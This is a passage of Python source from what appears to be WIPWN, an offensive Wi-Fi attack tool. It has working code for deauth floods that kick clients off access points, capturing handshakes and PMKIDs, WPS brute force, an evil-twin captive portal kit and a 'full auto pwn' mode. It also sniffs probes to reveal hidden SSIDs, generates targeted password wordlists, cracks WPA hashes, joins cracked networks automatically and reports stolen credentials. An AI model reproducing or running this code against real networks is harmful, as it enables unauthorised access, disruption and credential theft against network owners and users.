                loot.add_cracked(ssid, out["psk"], bssid, "wps-brute")
                loot.save()
        elif c == "5":
            rows = wps_scan(mon, seconds=_ask("seconds", 25, int))
            for r in rows:
                loot.add_wps(r["bssid"], r)
            loot.save()
            if rows:
                table(["BSSID", "CH", "WPS", "SSID"],
                      [[r["bssid"], r["channel"], "locked" if r["locked"] else "open", r["ssid"]]
                       for r in rows], "WPS")
        elif c == "6":
            path, cnt = capture_sae(mon, bssid, int(ch) if ch else None, seconds=_ask("seconds", 30, int))
            info("SAE frames: %d, capture: %s" % (cnt, path))
            info("pure WPA3 -> no offline crack; use transition-mode PMKID/handshake or eviltwin")
    finally:
        mon_disable(mon, base)


def interactive_crack(loot: Loot) -> None:
    hashes = loot.hashes()
    if not hashes:
        warn("no hashes in loot - capture first")
        return
    print_hashes(hashes)
    print()
    print("  1) dictionary (built-in common list)")
    print("  2) dictionary + rules")
    print("  3) custom wordlist")
    print("  4) mask brute force")
    print("  5) numeric brute force")
    print("  0) back")
    c = _ask("choice", "1")
    args = argparse.Namespace(rules=False, mask=None, numeric=False,
                              min_len=4, max_len=6, wordlist=None,
                              workers=None, max_seconds=None, external=False,
                              hashfile=None)
    if c == "1":
        pass
    elif c == "2":
        args.rules = True
    elif c == "3":
        args.wordlist = _ask("wordlist path", str(load_wordlist_default()))
    elif c == "4":
        args.mask = _ask("mask e.g. ?u?l?l?l?l?l?l?d?d", "?u?l?l?l?l?d?d?d")
    elif c == "5":
        args.numeric = True
        args.min_len = _ask("min len", 4, int)
        args.max_len = _ask("max len", 6, int)
    else:
        return
    records = hashes
    wl = Path(args.wordlist) if args.wordlist else None
    cands, total, label = _collect_candidates(args, wl)
    sess = CrackSession(records)
    sess.run(cands, total=total, label=label, max_seconds=args.max_seconds)
    hits = apply_hits(sess, loot, source=label)
    if hits:
        print()
        print_cracked(loot.cracked())
        if _confirm("connect to %s now" % hits[0]["ssid"]):
            connect_wifi(hits[0]["ssid"], hits[0]["psk"], loot=loot)
    else:
        bad("nothing found")


def interactive_connect(loot: Loot) -> None:
    cr = loot.cracked()
    if not cr:
        warn("no cracked networks yet")
        return
    print_cracked(cr)
    i = _ask("# to connect", 1, int)
    if not (1 <= i <= len(cr)):
        return
    c = cr[i - 1]
    iface = _iface_or_default(_ask("interface", "wlan0") if wifi_ifaces() else None)
    connect_wifi(c["ssid"], c["psk"], iface=iface, loot=loot)


def interactive_eviltwin() -> None:
    ssid = _ask("target SSID")
    if not ssid:
        return
    ch = _ask("channel", 6, int)
    d = build_eviltwin(ssid, ch)
    ok("kit in %s" % d)
    for f in sorted(d.iterdir()):
        hint(f.name)
    hint("read README.txt inside")


def cmd_menu(args: Any) -> int:
    init_colors()
    ensure_dirs()
    loot = Loot()
    while True:
        clear_screen()
        banner()
        net = len(loot.data["networks"])
        hs = len(loot.data["hashes"])
        ck = len(loot.data["cracked"])
        print(paint("  loot: %d networks · %d hashes · %d cracked" % (net, hs, ck), A.GRAY))
        print()
        menu = [
            ("1", "check environment / interfaces", A.BCYAN),
            ("2", "scan networks (monitor mode)", A.BCYAN),
            ("3", "attack target: handshake / PMKID / WPS / SAE", A.BYELLOW),
            ("4", "crack hashes (dict / rules / mask / numeric)", A.BGREEN),
            ("5", "connect to a cracked network", A.BGREEN),
            ("6", "evil twin / captive portal kit", A.BMAGENTA),
            ("7", "show loot", A.BCYAN),
            ("8", "export hashes (22000) + report", A.BCYAN),
            ("9", "toggle monitor mode on/off", A.BCYAN),
            ("10", "WPS lab: wpa_supplicant engine (no monitor) - pixie / pin / pbc / brute", A.BMAGENTA),
            ("11", "deauth attack (kick clients off an AP)", A.BYELLOW),
            ("12", "hidden SSID reveal (probe sniff)", A.BCYAN),
            ("13", "smart wordlist generator (from SSID/BSSID)", A.BGREEN),
            ("14", "HTML report", A.BCYAN),
            ("15", "hashcat (mode 22000) wrapper", A.BGREEN),
            ("16", "install / update dependencies", A.BCYAN),
            ("17", "wifi QR share (cracked network)", A.BCYAN),
            ("18", "BEAST MODE: full auto pwn", A.BMAGENTA),
            ("19", "connected clients on interface", A.BCYAN),
            ("0", "quit", A.GRAY),
        ]
        for k, txt, col in menu:
            print("  " + paint("[" + k + "]", col, A.BOLD) + "  " + txt)
        print()
        c = _ask("select", "0")
        try:
            if c == "1":
                cmd_check(argparse.Namespace())
            elif c == "2":
                interactive_scan(loot)
            elif c == "3":
                interactive_attack(loot)
            elif c == "4":
                interactive_crack(loot)
            elif c == "5":
                interactive_connect(loot)
            elif c == "6":
                interactive_eviltwin()
            elif c == "7":
                print_networks(loot.nets())
                print_hashes(loot.hashes())
                print_cracked(loot.cracked())
            elif c == "8":
                if loot.hashes():
                    p = export_hashes_22000(loot.hashes())
                    ok("hashes -> %s" % p)
                r = write_report(loot)
                ok("report -> %s" % r)
            elif c == "9":
                act = _ask("monitor: [on] / off", "on")
                cmd_mon(argparse.Namespace(action=("up" if act.startswith("on") else "down"),
                                           iface=_ask("iface", _iface_or_default(None))))
            elif c == "10":
                interactive_wps_lab(loot)
            elif menu_ext_dispatch(c, loot):
                pass
            elif c == "0" or c == "":
                return 0
        except ShError as e:
            bad(str(e))
        except Exception as e:
            bad("error: %s" % e)
            if os.environ.get("WIPWN_DEBUG"):
                traceback.print_exc()
        try:
            input(paint("\n  press ENTER to continue", A.GRAY))
        except EOFError:
            return 0


# =====================================================================
#  self test
# =====================================================================

def selftest() -> int:
    fails = 0

    def check(name: str, cond: bool) -> None:
        nonlocal fails
        if cond:
            ok("selftest: " + name)
        else:
            bad("selftest FAILED: " + name)
            fails += 1

    psk = "Hunter2!"
    ssid = b"BeastTest"
    ap = mac_b("02:11:22:33:44:55")
    sta = mac_b("02:aa:bb:cc:dd:ee")
    anonce = bytes(range(32))
    snonce = bytes(range(32, 64))

    pmk = pmk_from_psk(psk, ssid)
    pmkid = calc_pmkid(pmk, ap, sta)

    check("pmk length", len(pmk) == 32)
    check("pmkid len", len(pmkid) == 16)

    # build a synthetic M2 with a valid MIC
    eapol = bytearray(99)
    eapol[0] = 2
    eapol[1] = 3
    struct.pack_into(">H", eapol, 2, 95)
    eapol[4] = 2
    struct.pack_into(">H", eapol, 5, 0x018A)  # version 2 + ack + mic
    eapol[17:49] = snonce
    ptk = derive_ptk(pmk, ap, sta, anonce, snonce, 2)
    check("ptk 48 bytes", len(ptk) == 48)
    mic = eapol_mic(bytes(eapol), ptk[:16], 2)
    eapol[81:97] = mic

    rec1 = {"type": "01", "pmkid": pmkid, "ap": ap, "sta": sta, "essid": ssid}
    rec2 = {"type": "02", "mic": mic, "ap": ap, "sta": sta, "essid": ssid,
            "nonce": anonce, "eapol": bytes(eapol), "keyver": 2}

    t1 = CrackTask(rec1)
    t2 = CrackTask(rec2)
    check("pmkid verify good", t1.check(psk) and not t1.check("nope"))
    check("handshake verify good", t2.check(psk) and not t2.check("nope"))

    # 22000 roundtrip
    line1 = build_22000(rec1)
    line2 = build_22000(rec2)
    p1 = parse_22000(line1)
    p2 = parse_22000(line2)
    check("22000 type01 roundtrip", p1 is not None and CrackTask(p1).check(psk))
    check("22000 type02 roundtrip", p2 is not None and CrackTask(p2).check(psk))

    # mask + numeric generators
    check("mask total", mask_total("?d?d?l") == 100 * 26)
    first = list(itertools.islice(iter_mask("?d?d"), 5))
    check("mask order", first == ["00", "01", "02", "03", "04"])
    num = list(itertools.islice(iter_numeric(1, 2, 8), 4))
    check("numeric order", num == ["8", "9", "10", "11"])

    # session with multiprocessing
    sess = CrackSession([rec1, rec2], workers=2, quiet=True)
    hits = sess.run(iter(["wrong1", "wrong2", psk, "zzz"]))
    check("session found both", len(hits) == 2 and all(v == psk for v in hits.values()))

    # pcap writer + reader roundtrip
    ensure_dirs()
    tmp = CAP_DIR / "selftest.cap"
    with open(tmp, "wb") as f:
        write_pcap_header(f)
        # beacon frame with SSID + RSN (akm 2)
        ssid_ie = bytes([0, len(ssid)]) + ssid
        rsn_body = (struct.pack("<H", 1) + b"\x00\x0f\xac\x04" +
                    struct.pack("<H", 1) + b"\x00\x0f\xac\x04" +
                    struct.pack("<H", 1) + b"\x00\x0f\xac\x02" +
                    struct.pack("<H", 0))
        rsn_ie = bytes([48, len(rsn_body)]) + rsn_body
        beacon = (b"\x80\x00" + b"\x00\x00" + b"\xff" * 6 + ap + ap + b"\x00\x00" +
                  b"\x00" * 8 + struct.pack("<H", 100) + struct.pack("<H", 0x0401) +
                  ssid_ie + rsn_ie)
        raw = RADIOTAP_TX + beacon
        f.write(struct.pack("<IIII", 1, 0, len(raw), len(raw)))
        f.write(raw)
    bi = beacon_info(beacon)
    check("beacon parse", bi is not None and bi["ssid"] == "BeastTest" and 2 in bi["akm"])
    check("pcap reader", any(strip_link(lt, raw) for lt, raw in iter_capture(tmp)))
    try:
        tmp.unlink()
    except Exception:
        pass

    print()
    if fails:
        bad("%d self test(s) failed" % fails)
        return 1
    ok("all self tests passed")
    return 0


def cmd_selftest(args: Any) -> int:
    return selftest()


# =====================================================================
#  WIPWN 4.0.0  ·  extended arsenal
#  author: Mohammad Alamin  ·  Github: @anbuinfosec  ·  tg @AnbuSoft
# =====================================================================

import urllib.parse as _urlparse
import urllib.request as _urlrequest


# ---------------------------------------------------------------------
#  platform detection + installer (termux pkg / apt / dnf / pacman / brew)
# ---------------------------------------------------------------------

def platform_name() -> str:
    """Return one of: termux, linux, macos, windows."""
    if sys.platform.startswith("darwin"):
        return "macos"
    if os.name == "nt":
        return "windows"
    for marker in ("/data/data/com.termux", "/data/data/com.termux/files/usr"):
        try:
            if Path(marker).exists():
                return "termux"
        except Exception:
            pass
    if has("termux-info"):
        return "termux"
    return "linux"


TERMUX_INSTALL_LINE = (
    "pkg install -y iw iproute2 openssl-tool wpa-supplicant aircrack-ng reaver "
    "pixiewps hcxdumptool hcxtools hashcat hostapd dnsmasq macchanger qrencode net-tools"
)

INSTALL_PROFILES = {
    "termux": {
        "core": ["python", "root-repo", "tsu", "iw", "iproute2", "openssl-tool",
                 "wpa-supplicant"],
        "wps": ["reaver", "pixiewps", "aircrack-ng"],
        "full": ["hcxdumptool", "hcxtools", "hashcat", "hostapd", "dnsmasq",
                 "macchanger", "qrencode", "net-tools", "wireless-tools"],
    },
    "deb": {
        "core": ["python3", "iw", "iproute2", "wireless-tools", "wpasupplicant"],
        "wps": ["aircrack-ng", "reaver", "pixiewps"],
        "full": ["hcxdumptool", "hcxtools", "hashcat", "hostapd", "dnsmasq",
                 "macchanger", "qrencode", "net-tools"],
    },
    "rpm": {
        "core": ["python3", "iw", "iproute", "wireless-tools", "wpa_supplicant"],
        "wps": ["aircrack-ng", "reaver", "pixiewps"],
        "full": ["hcxdumptool", "hcxtools", "hashcat", "hostapd", "dnsmasq",
                 "macchanger", "qrencode", "net-tools"],
    },
    "arch": {
        "core": ["python", "iw", "iproute2", "wireless_tools", "wpa_supplicant"],
        "wps": ["aircrack-ng", "reaver", "pixiewps"],
        "full": ["hcxdumptool", "hcxtools", "hashcat", "hostapd", "dnsmasq",
                 "macchanger", "qrencode", "net-tools"],
    },
    "brew": {
        "core": ["python3"],
        "wps": ["aircrack-ng", "reaver", "pixiewps"],
        "full": ["hashcat", "hcxtools", "hcxdumptool", "qrencode"],
    },
}


def install_plan(profile: str = "core", update: bool = True) -> List[List[str]]:
    """Build the list of package-manager commands for the current platform."""
    plat = platform_name()
    if plat == "windows":
        return []
    if plat == "termux":
        fam, upd, inst = "termux", ["pkg", "update", "-y"], ["pkg", "install", "-y"]
    elif plat == "macos":
        if not has("brew"):
            return []
        fam, upd, inst = "brew", ["brew", "update"], ["brew", "install"]
    else:
        if has("apt-get"):
            fam, upd, inst = "deb", ["apt-get", "update", "-y"], ["apt-get", "install", "-y"]
        elif has("dnf"):
            fam, upd, inst = "rpm", ["dnf", "makecache", "--refresh"], ["dnf", "install", "-y"]
        elif has("pacman"):
            fam, upd, inst = "arch", ["pacman", "-Sy", "--noconfirm"], ["pacman", "-S", "--noconfirm"]
        else:
            return []
    prof = INSTALL_PROFILES[fam]
    pkgs = list(prof["core"])
    if profile in ("wps", "full"):
        pkgs += prof["wps"]
    if profile == "full":
        pkgs += prof["full"]
    cmds: List[List[str]] = []
    if update and fam != "brew":
        cmds.append(upd)
    if fam == "brew":
        cmds.append(upd if update else inst + pkgs)
        if update:
            cmds.append(inst + pkgs)
    else:
        cmds.append(inst + pkgs)
    if fam == "termux":
        cmds.append(["termux-setup-storage"])
    return cmds


def cmd_install(args: Any) -> int:
    banner(compact=True)
    plat = platform_name()
    profile = "full" if getattr(args, "full", False) else (
        "wps" if getattr(args, "wps", False) else "core")
    if plat == "windows":
        box("WIPWN needs a POSIX wireless stack", [
            "Monitor mode / raw 802.11 injection is not available on Windows.",
            "Use Termux (Android), a Linux machine, Kali in WSL2, or macOS.",
        ], A.BYELLOW)
        return 1
    cmds = install_plan(profile, update=not getattr(args, "no_update", False))
    if not cmds:
        bad("no supported package manager found (pkg / apt-get / dnf / pacman / brew)")
        return 1
    info("platform: %s   profile: %s" % (plat, profile))
    need_root = plat != "termux" and hasattr(os, "geteuid") and os.geteuid() != 0
    for cmd in cmds:
        step("$ " + " ".join(cmd))
        if getattr(args, "dry_run", False):
            continue
        try:
            p = run(cmd, timeout=1800, root=need_root)
        except Exception as e:
            bad("failed: %s" % e)
            hint("run it manually: %s" % " ".join(cmd))
            return 1
        if p.returncode != 0:
            warn("%s exited with %s — continuing" % (cmd[0], p.returncode))
    if getattr(args, "dry_run", False):
        info("dry run only — nothing installed")
        return 0
    ok("install pass finished — now run:  wipwn.py check")
    return 0


def cmd_doctor(args: Any) -> int:
    rc = cmd_check(argparse.Namespace())
    loot = Loot()
    print()
    info("platform ........ %s" % platform_name())
    info("python .......... %s" % sys.version.split()[0])
    info("loot ............ %s" % loot.path)
    info("loot contents ... %d networks · %d hashes · %d cracked" % (
        len(loot.data.get("networks", {})), len(loot.data.get("hashes", [])),
        len(loot.data.get("cracked", []))))
    missing = [t for t in ("iw", "wpa_supplicant", "wpa_cli") if not which(t)]
    if missing:
        warn("missing core tools: %s" % ", ".join(missing))
        hint("fix:  wipwn.py install --core")
    else:
        ok("core toolchain present")
    return rc


# ---------------------------------------------------------------------
#  OUI vendor lookup (offline table + optional online api)
# ---------------------------------------------------------------------

OUI_OFFLINE = {
    "B8:27:EB": "Raspberry Pi Foundation",
    "DC:A6:32": "Raspberry Pi Trading",
    "E4:5F:01": "Raspberry Pi Trading",
    "00:0C:29": "VMware",
    "00:50:56": "VMware",
    "00:05:69": "VMware",
    "08:00:27": "Oracle VirtualBox",
    "52:54:00": "QEMU virtual NIC",
    "00:1A:11": "Google",
    "3C:5A:B4": "Google",
    "F4:F5:D8": "Google",
    "00:17:88": "Philips Lighting (Hue)",
}


def oui_of(mac: Any) -> str:
    try:
        return mac_s(mac_b(mac)).upper()[:8]
    except Exception:
        return str(mac or "").upper().replace("-", ":")[:8]


def vendor_of(mac: Any, online: bool = True) -> str:
    oui = oui_of(mac)
    if oui in OUI_OFFLINE:
        return OUI_OFFLINE[oui]
    if not online:
        return "unknown"
    try:
        url = "https://api.macvendors.com/" + _urlparse.quote(oui)
        req = _urlrequest.Request(url, headers={"User-Agent": "WIPWN/%s" % VERSION})
        with _urlrequest.urlopen(req, timeout=6) as r:
            txt = r.read(200).decode("utf-8", "replace").strip()
        if txt and "not found" not in txt.lower() and "invalid" not in txt.lower():
            return txt
    except Exception as e:
        debug_log("vendor lookup: %s" % e)
    return "unknown"


def cmd_vendor(args: Any) -> int:
    banner(compact=True)
    online = not getattr(args, "offline", False)
    if getattr(args, "scan", False):
        loot = Loot()
        nets = loot.nets()
        if not nets:
            warn("loot is empty — run a scan first")
            return 1
        rows = []
        for i, n in enumerate(nets, 1):
            b = n.get("bssid", "")
            rows.append([i, b, vendor_of(b, online)[:32], n.get("ssid") or "<hidden>"])
        table(["#", "BSSID", "VENDOR", "SSID"], rows, "oui vendors")
        return 0
    mac = getattr(args, "mac", None)
    if not mac:
        bad("usage:  wipwn.py vendor <mac|bssid>   |   wipwn.py vendor --scan")
        return 1
    print("  %s  ->  %s" % (oui_of(mac), vendor_of(mac, online)))
    return 0


# ---------------------------------------------------------------------
#  deauth flood (standalone, keeps the monitor interface alive)
# ---------------------------------------------------------------------

def cmd_deauth(args: Any) -> int:
    require_root()
    loot = Loot()
    if not getattr(args, "bssid", None):
        t = pick_network(loot)
        if not t:
            return 1
        bssid = (t.get("bssid") or "").lower()
    else:
        bssid = mac_s(mac_b(args.bssid)).lower()
    ch, ssid = _loot_channel_ssid(loot, bssid)
    if getattr(args, "channel", None):
        ch = args.channel
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    info("deauth -> %s  ch=%s  %s" % (bssid, ch, ssid or ""))
    rounds = 0
    try:
        if ch:
            set_channel(mon, ch)
        while True:
            deauth_attack(mon, bssid, client=getattr(args, "client", None),
                          count=getattr(args, "count", 8) or 8)
            rounds += 1
            if not getattr(args, "continuous", False):
                break
            want = getattr(args, "rounds", 0) or 0
            if want and rounds >= want:
                break
            time.sleep(max(0.05, getattr(args, "delay", 0.5) or 0.5))
    finally:
        if not getattr(args, "no_restore", False):
            mon_disable(mon, base)
    ok("deauth sent (%d burst%s)" % (rounds, "" if rounds == 1 else "s"))
    return 0


# ---------------------------------------------------------------------
#  hidden SSID reveal / probe sniffing
# ---------------------------------------------------------------------

def _rt_strip(raw: bytes) -> Optional[bytes]:
    if len(raw) < 8:
        return None
    rtlen = struct.unpack_from("<H", raw, 2)[0]
    if rtlen < 8 or rtlen > len(raw):
        return None
    return raw[rtlen:]


def parse_probe_frame(frame: bytes) -> Optional[Dict[str, Any]]:
    """Parse probe request / probe response / beacon into ssid + addresses."""
    p = parse_80211(frame)
    if not p or p["ftype"] != 0:
        return None
    st = p["subtype"]
    if st not in (4, 5, 8):
        return None
    body = p["body"]
    off = 4 if st == 4 else 12
    if len(body) < off:
        return None
    ies = parse_ies(body[off:])
    ssid = ""
    if 0 in ies and ies[0]:
        ssid = ies[0][0].decode("utf-8", "replace")
    return {
        "subtype": st,
        "ssid": ssid,
        "bssid": mac_s(p["bssid"]).lower(),
        "sta": mac_s(p["addr2"]).lower(),
    }


def sniff_probes(iface: str, seconds: float, channel: Optional[int] = None,
                 hop: bool = True) -> Dict[str, Any]:
    """Sniff 802.11 probe traffic on a monitor interface."""
    out: Dict[str, Any] = {"ok": False, "seen": 0, "probes": {},
                           "aps": {}, "hidden": {}}
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        s.bind((iface, 0))
    except Exception as e:
        debug_log("probe sniff socket: %s" % e)
        return out
    s.settimeout(0.4)
    out["ok"] = True
    stop_evt = threading.Event()
    if hop and channel is None:
        chans = list(range(1, 14)) + [36, 40, 44, 48, 52, 56, 60, 64, 100, 104,
                                      108, 112, 116, 120, 124, 128, 132, 136, 140,
                                      149, 153, 157, 161, 165]
        threading.Thread(target=hop_channels,
                         args=(iface, chans, stop_evt, 0.3), daemon=True).start()
    aps: Dict[str, str] = {}
    hidden_flag = set()
    probes: Dict[str, set] = {}
    start = time.time()
    try:
        while time.time() - start < seconds:
            try:
                raw = s.recv(65535)
            except socket.timeout:
                continue
            except Exception:
                break
            frame = _rt_strip(raw)
            if not frame:
                continue
            pf = parse_probe_frame(frame)
            if not pf:
                continue
            out["seen"] += 1
            st = pf["subtype"]
            if st == 8:
                if pf["ssid"]:
                    aps.setdefault(pf["bssid"], pf["ssid"])
                else:
                    hidden_flag.add(pf["bssid"])
            elif st == 5 and pf["ssid"]:
                aps[pf["bssid"]] = pf["ssid"]
            elif st == 4 and pf["ssid"]:
                probes.setdefault(pf["sta"], set()).add(pf["ssid"])
    finally:
        stop_evt.set()
        try:
            s.close()
        except Exception:
            pass
    out["aps"] = aps
    out["probes"] = probes
    out["hidden"] = {b: s for b, s in aps.items() if b in hidden_flag}
    return out


def cmd_hidden(args: Any) -> int:
    require_root()
    loot = Loot()
    iface = _iface_or_default(getattr(args, "iface", None))
    res = mon_enable(iface)
    if not res:
        return 1
    mon, base = res
    ch = getattr(args, "channel", None)
    try:
        if ch:
            set_channel(mon, ch)
        info("sniffing probe traffic for %ss ..." % (getattr(args, "seconds", 30) or 30))
        out = sniff_probes(mon, seconds=float(getattr(args, "seconds", 30) or 30),
                           channel=ch, hop=not getattr(args, "no_hop", False))
    finally:
        if not getattr(args, "no_restore", False):
            mon_disable(mon, base)
    if not out.get("ok"):
        bad("could not open a raw socket on %s" % mon)
        return 1
    if out["hidden"]:
        ok("hidden SSID(s) revealed:")
        for b, s in out["hidden"].items():
            print("     %s  ->  %s" % (paint(b, A.BCYAN), paint(s, A.BGREEN, A.BOLD)))
            loot.add_network({"bssid": b, "ssid": s})
    else:
        info("no hidden SSIDs revealed in this window")
    if out["probes"]:
        rows = []
        for sta, ssids in list(out["probes"].items())[:60]:
            rows.append([sta, ", ".join(sorted(ssids))[:64]])
        table(["CLIENT", "PROBED SSIDS"], rows, "probe requests")
    loot.save()
    return 0


# ---------------------------------------------------------------------
#  smart Wi-Fi wordlist generator
# ---------------------------------------------------------------------

WIFI_SEEDS = [
    "12345678", "123456789", "1234567890", "password", "Password", "password1",
    "password123", "Password@123", "admin123", "admin@123", "qwertyuiop",
    "1q2w3e4r", "1qaz2wsx", "iloveyou", "internet", "wifi", "wifi1234",
    "homewifi", "mywifi", "wifihome", "airtel", "airtel123", "jio", "jio1234",
    "bsnl", "bsnl123", "vodafone", "vodafone123", "tplink", "tplink123",
    "tp-link", "dlink", "netgear", "linksys", "xiaomi", "huawei", "honor",
    "oppo", "vivo", "samsung", "android", "hotspot", "guest", "default",
    "changeme", "letmein", "welcome", "welcome1", "test1234", "actiontec",
    "belkin", "asdfghjkl", "zxcvbnm123", "qwerty123", "abc12345", "11111111",
    "00000000", "88888888", "99999999", "12341234", "11223344", "78612345",
]

WIFI_SUFFIXES = [
    "", "1", "2", "12", "123", "1234", "12345", "123456", "000", "0000",
    "007", "111", "1111", "321", "786", "999", "9999", "01", "02", "10",
    "20", "101", "2020", "2021", "2022", "2023", "2024", "2025", "2026",
    "@123", "@1234", "!", "!!", "#1", "123!", "_123", "-123", "123@",
]


def iter_smart_words(ssid: str = "", bssid: str = "", limit: int = 200000) -> Iterator[str]:
    """Build a Wi-Fi-targeted candidate stream from an SSID / BSSID."""
    seen = set()
    count = 0

    def base_words() -> List[str]:
        bases: List[str] = []
        raw = (ssid or "").strip()
        if raw:
            bases += [raw, raw.lower(), raw.upper(), raw.capitalize(),
                      raw.replace(" ", ""), raw.replace(" ", "_"),
                      raw.replace("-", ""), raw.replace("_", "")]
            for tok in re.split(r"[^0-9A-Za-z]+", raw):
                if tok:
                    bases += [tok, tok.lower(), tok.capitalize(), tok.upper()]
            m = re.match(r"^([A-Za-z]+)(\d+)$", raw)
            if m:
                bases += [m.group(1), m.group(1).lower(), m.group(1).capitalize()]
        if bssid:
            try:
                hx = mac_hex(mac_b(bssid)).lower()
            except Exception:
                hx = ""
            if hx:
                bases += [hx[-4:], hx[-6:], hx[-4:].upper()]
        return list(dict.fromkeys([b for b in bases if b]))

    def gen() -> Iterator[str]:
        for b in base_words():
            for suf in WIFI_SUFFIXES:
                yield b + suf
        for w in WIFI_SEEDS:
            yield w
        for b in base_words():
            low = b.lower()
            for suf in ("@123", "123", "!@#", "1234"):
                yield low + suf

    for w in gen():
        w = w.strip()
        if len(w) < 8 or len(w) > 63:
            continue
        if w in seen:
            continue
        seen.add(w)
        yield w
        count += 1
        if count >= limit:
            break


def cmd_wordlist(args: Any) -> int:
    banner(compact=True)
    loot = Loot()
    targets: List[Tuple[str, str]] = []
    if getattr(args, "ssid", None):
        targets.append((args.ssid, getattr(args, "bssid", "") or ""))
    elif getattr(args, "all", False):
        for n in loot.nets():
            targets.append((n.get("ssid") or "", n.get("bssid") or ""))
    else:
        n = pick_network(loot)
        if not n:
            return 1
        targets.append((n.get("ssid") or "", n.get("bssid") or ""))
    if not targets:
        bad("no target SSID")
        return 1
    ensure_dirs()
    out = Path(args.out) if getattr(args, "out", None) else (WL_DIR / ("smart-%s.txt" % ts_file()))
    total = 0
    with open(out, "w", encoding="utf-8") as f:
        for s, b in targets:
            for w in iter_smart_words(s, b):
                f.write(w + "\n")
                total += 1
    ok("wrote %d candidate(s) -> %s" % (total, out))
    if getattr(args, "crack", False):
        ns = argparse.Namespace(hashfile=None, wordlist=str(out), rules=False,
                                mask=None, numeric=False, min_len=4, max_len=6,
                                workers=None, max_seconds=None, external=False)
        return cmd_crack(ns)
    hint("use it:  wipwn.py crack -w %s" % out)
    return 0


# ---------------------------------------------------------------------
#  HTML loot report
# ---------------------------------------------------------------------

def _html_escape(s: Any) -> str:
    return (str(s if s is not None else "")
            .replace("&", "&amp;").replace("<", "&lt;")
            .replace(">", "&gt;").replace('"', "&quot;"))


def write_html_report(loot: Loot, path: Optional[Path] = None) -> Path:
    ensure_dirs()
    path = Path(path) if path else (LOOT_DIR / ("report-%s.html" % ts_file()))
    nets = loot.nets()
    cracked = loot.cracked()
    hashes = loot.hashes()
    css = ("body{background:#0d1117;color:#c9d1d9;font:14px/1.5 -apple-system,"
           "Segoe UI,Roboto,sans-serif;margin:0;padding:24px}"
           "h1{color:#58a6ff;font-size:22px;margin:0 0 4px}"
           "h2{color:#d2a8ff;font-size:17px;margin:26px 0 8px}"
           "table{border-collapse:collapse;width:100%;margin-bottom:10px}"
           "th,td{border:1px solid #30363d;padding:6px 9px;text-align:left;"
           "vertical-align:top;word-break:break-all}"
           "th{background:#161b22;color:#8b949e}"
           "tr:nth-child(even) td{background:#11151c}"
           ".ok{color:#3fb950;font-weight:600}.muted{color:#8b949e}"
           "code{color:#79c0ff}")
    rows = []
    rows.append("<!doctype html><html><head><meta charset='utf-8'>")
    rows.append("<meta name='viewport' content='width=device-width,initial-scale=1'>")
    rows.append("<title>WIPWN report</title><style>%s</style></head><body>" % css)
    rows.append("<h1>WIPWN %s · wireless audit report</h1>" % _html_escape(VERSION))
    rows.append("<div class='muted'>%s · author %s · %s · %s</div>" % (
        _html_escape(now_str()), _html_escape(AUTHOR), _html_escape(GITHUB),
        _html_escape(TELEGRAM)))
    rows.append("<p>%d networks · %d hashes · %d cracked</p>" % (
        len(nets), len(hashes), len(cracked)))

    rows.append("<h2>Cracked credentials</h2>")
    if cracked:
        rows.append("<table><tr><th>SSID</th><th>Password</th><th>BSSID</th>"
                    "<th>Source</th><th>Time</th></tr>")
        for c in cracked:
            rows.append("<tr><td>%s</td><td class='ok'>%s</td><td>%s</td><td>%s</td>"
                        "<td>%s</td></tr>" % (
                            _html_escape(c.get("ssid")), _html_escape(c.get("psk")),
                            _html_escape(c.get("bssid")), _html_escape(c.get("source")),
                            _html_escape(c.get("time"))))
        rows.append("</table>")
    else:
        rows.append("<p class='muted'>none yet</p>")

    rows.append("<h2>Networks</h2>")
    if nets:
        rows.append("<table><tr><th>#</th><th>SSID</th><th>BSSID</th><th>CH</th>"
                    "<th>RSSI</th><th>ENC</th><th>WPS</th></tr>")
        for i, n in enumerate(nets, 1):
            rows.append("<tr><td>%d</td><td>%s</td><td>%s</td><td>%s</td><td>%s</td>"
                        "<td>%s</td><td>%s</td></tr>" % (
                            i, _html_escape(n.get("ssid") or "<hidden>"),
                            _html_escape(n.get("bssid")), _html_escape(n.get("channel")),
                            _html_escape(n.get("rssi")), _html_escape(n.get("enc")),
                            "yes" if n.get("wps") else "no"))
        rows.append("</table>")
    else:
        rows.append("<p class='muted'>no networks recorded</p>")

    rows.append("<h2>Captured hashes</h2>")
    if hashes:
        rows.append("<table><tr><th>#</th><th>Type</th><th>AP</th><th>Client</th>"
                    "<th>SSID</th></tr>")
        for i, h in enumerate(hashes, 1):
            ess = ""
            try:
                ess = rec_essid_bytes(h).decode("utf-8", "replace")
            except Exception:
                ess = h.get("ssid_str") or ""
            rows.append("<tr><td>%d</td><td>%s</td><td>%s</td><td>%s</td><td>%s</td></tr>" % (
                i, _html_escape(h.get("type")), _html_escape(mac_s(h.get("ap", b""))),
                _html_escape(mac_s(h.get("sta", b""))), _html_escape(ess)))
        rows.append("</table>")
    else:
        rows.append("<p class='muted'>no hashes captured</p>")

    rows.append("<p class='muted'>generated by WIPWN %s</p></body></html>" % _html_escape(VERSION))
    path.write_text("\n".join(rows), encoding="utf-8")
    return path


def cmd_report(args: Any) -> int:
    loot = Loot()
    p = write_html_report(loot, Path(args.out) if getattr(args, "out", None) else None)
    ok("html report -> %s" % p)
    return 0


# ---------------------------------------------------------------------
#  hashcat (mode 22000) wrapper
# ---------------------------------------------------------------------

HASHCAT_RULE_PATHS = [
    "/usr/share/hashcat/rules/best64.rule",
    "/usr/share/hashcat/rules/rockyou-30000.rule",
    "/opt/homebrew/share/hashcat/rules/best64.rule",
    "/data/data/com.termux/files/usr/share/hashcat/rules/best64.rule",
    "/data/data/com.termux/files/usr/share/hashcat/rules/rockyou-30000.rule",
]


def _hashcat_rule() -> Optional[str]:
    for p in HASHCAT_RULE_PATHS:
        if Path(p).exists():
            return p
    pref = os.environ.get("PREFIX") or ""
    if pref:
        p2 = Path(pref) / "share/hashcat/rules/best64.rule"
        if p2.exists():
            return str(p2)
    return None


def cmd_hashcat(args: Any) -> int:
    loot = Loot()
    if getattr(args, "hashfile", None):
        p = Path(args.hashfile)
        if not p.exists():
            die("hash file not found: %s" % p)
        records = load_hash_file(p)
    else:
        records = loot.hashes()
    if not records:
        bad("no hashes in loot — capture a handshake / PMKID first")
        return 1
    hc = export_hashes_22000(records)
    ok("22000 hashes -> %s (%d)" % (hc, len(records)))
    if not has("hashcat"):
        hint("hashcat missing — install it:  wipwn.py install --full")
        return 1
